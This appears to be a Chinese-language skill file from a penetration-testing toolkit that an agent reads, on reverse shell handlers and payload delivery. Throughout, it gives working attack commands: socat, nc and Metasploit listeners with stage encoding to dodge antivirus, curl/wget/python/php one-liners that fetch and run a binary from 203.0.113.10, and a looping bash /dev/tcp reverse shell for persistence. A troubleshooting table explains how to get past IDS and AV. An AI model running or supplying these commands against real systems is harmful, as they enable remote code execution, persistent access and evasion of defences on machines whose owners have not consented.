---
name: shell-handler
category: 突破与持久化
requires: []
summary: 反弹 Shell 监听与载荷投递：nc/socat/msf 三种 handler 的取舍、编码器选择、会话保活与失败判据
---

# shell-handler —— 监听器与载荷投递

## 三种 handler 怎么选

| handler | 启动 | 优点 | 缺点 | 适合 |
| --- | --- | --- | --- | --- |
| `nc` | `nc -lvnp 9443` | 秒起、零依赖 | 不能多会话、无加密、Ctrl+C 易断 | 快速验证 RCE 能不能回连 |
| `socat` | `socat TCP-L:9443,reuseaddr,fork EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane` | 直接给 PTY、可多连、可留日志 | 参数多，配错就静默失败 | **首选**，尤其要交互式 |
| `msfconsole` | `use multi/handler` + payload | 编码器、迁移、后渗透模块齐全 | 重、启动慢、容易被 AV 认 | 需要 meterpreter 能力或 Windows 目标 |

## socat（推荐默认）

```bash
# 唯一要注意：fork 会让多连接共用一个 shell，需要每条连接独立进程时用下面的
socat -d -d TCP-LISTEN:9443,reuseaddr,fork EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane

# 带日志（务必开，事后复盘全靠它）
socat -d -d -lf /home/op/ops/9443.log TCP-LISTEN:9443,reuseaddr,fork \
      EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane
```

## nc 的坑

```bash
nc -lvnp 9443          # OpenBSD netcat
ncat -lvnp 9443        # nmap 版，参数更一致
nc -lvp 9443 -e /bin/bash   # 传统版，-e 在 OpenBSD 版里没有
```
- OpenBSD 版**没有 `-e`**，只能用目标侧反向连
- `-v` 有时会把二进制数据污染到终端，处理二进制会话时去掉 `-v`

## msf handler

```bash
msfconsole -q -x "
use exploit/multi/handler;
set PAYLOAD windows/x64/meterpreter/reverse_tcp;
set LHOST 203.0.113.10;
set LPORT 9443;
set ExitOnSession false;
set EnableStageEncoding true;
run -j"
```

关键项：
- `ExitOnSession false` —— 不然收到一个会话就退出
- `EnableStageEncoding true` —— stage 传输时编码，降 AV 命中
- `set AutoRunScript post/multi/manage/shell_to_meterpreter` —— 从普通 shell 升级

## 载荷投递（目标出网受限时按序尝试）

```bash
# 1) 直连下载
curl -s -o /tmp/a http://203.0.113.10:9000/a && chmod +x /tmp/a && /tmp/a
wget -q http://203.0.113.10:9000/a -O /tmp/a

# 2) 无 curl/wget：用解释器
python3 -c "import urllib.request as u;u.urlretrieve('http://203.0.113.10:9000/a','/tmp/a')"
php -r "file_put_contents('/tmp/a',file_get_contents('http://203.0.113.10:9000/a'));"

# 3) 只能出 DNS：把载荷切块走 DNS 查询（慢，但能过最严的白名单）
#    推荐用 dnscat2 / iodine，别自己手搓

# 4) 只能走内网代理：先建隧道再投递
export http_proxy=http://127.0.0.1:1080 && curl ...
```

Windows 侧见 `tai skill read vps-reverse-shell` 的 certutil / bitsadmin / PowerShell 段落。

## 失败判据（别瞎试，按这张表排查）

| 现象 | 判断 | 动作 |
| --- | --- | --- |
| 监听端完全没反应 | 目标**没有出网**或端口被出向防火墙拦 | 换 443/80，用 `curl -m 5` 先测出网 |
| 有连接但立刻断 | 载荷语法错 / shell 不存在 | 换 `sh`、检查 `/bin/bash` 是否存在 |
| 连上但输入无回显 | 不是 TTY，或 stdin 没接 | 用 socat 的 `pty,stderr`，或做 TTY 升级 |
| 反复重连 | 载荷有循环重启逻辑 / 被 AV 杀后重启 | 看目标进程列表，换无文件方式 |
| 一连就被断开并封 IP | 触发了 IDS 的反弹 shell 特征 | 换端口到 443，加 TLS 包装（socat openssl） |

## 会话保活

```bash
# 目标侧：断线自动重连（受控场景用，注意别做成挖矿那种常驻）
while true; do bash -i >& /dev/tcp/203.0.113.10/9443 0>&1; sleep 30; done
```

**注意**：常驻重连会被 EDR 和流量设备标记为恶意行为。渗透项目里它还有个副作用——
**你可能忘了它还在跑**。所以：只用 `socat` 单次会话 + 台账记录，别上死循环。

## 落库

```powershell
node E:\DSH\tai-kit\bin\tai.mjs evidence add-note "9443 handler 起于 14:20，收到 www-data shell" --note "handler 记录"
node E:\DSH\tai-kit\bin\tai.mjs chain step ch_xxx --stage boundary --action "反弹 shell 落地" `
  --command "socat TCP-L:9443,reuseaddr,fork EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane"
```
